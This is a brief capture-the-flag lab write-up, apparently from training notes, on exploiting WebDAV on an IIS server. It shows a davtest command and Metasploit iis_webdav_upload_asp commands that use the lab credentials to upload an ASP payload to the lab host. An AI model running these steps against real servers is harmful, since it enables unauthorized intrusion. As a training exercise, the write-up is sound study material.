# Windows: IIS Server: WebDav Metasploit

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine will be accessible at **demo.ine.local**.

**Objective:** Exploit the WebDAV service and retrieve the flag!

**The following username and password may be used to access the service:**

|          |                  |
| -------- | ---------------- |
| Username | Password         |
| bob      | password\_123321 |

## Tools

* Metasploit
* DAVTest
* Cadaver

## Writeup

```sh
davtest -url http://demo.ine.local/webdav -auth bob:password_123321
```

<figure><img src="../../../../../.gitbook/assets/image (446).png" alt=""><figcaption></figcaption></figure>

```sh
msfconsole
use exploit/windows/iis/iis_webdav_upload_asp 
set rhost demo.ine.local
set HttpUsername bob
set HttpPassword password_123321
set PATH /webdav/metasploit%RAND%.asp
```

<figure><img src="../../../../../.gitbook/assets/image (447).png" alt=""><figcaption></figcaption></figure>
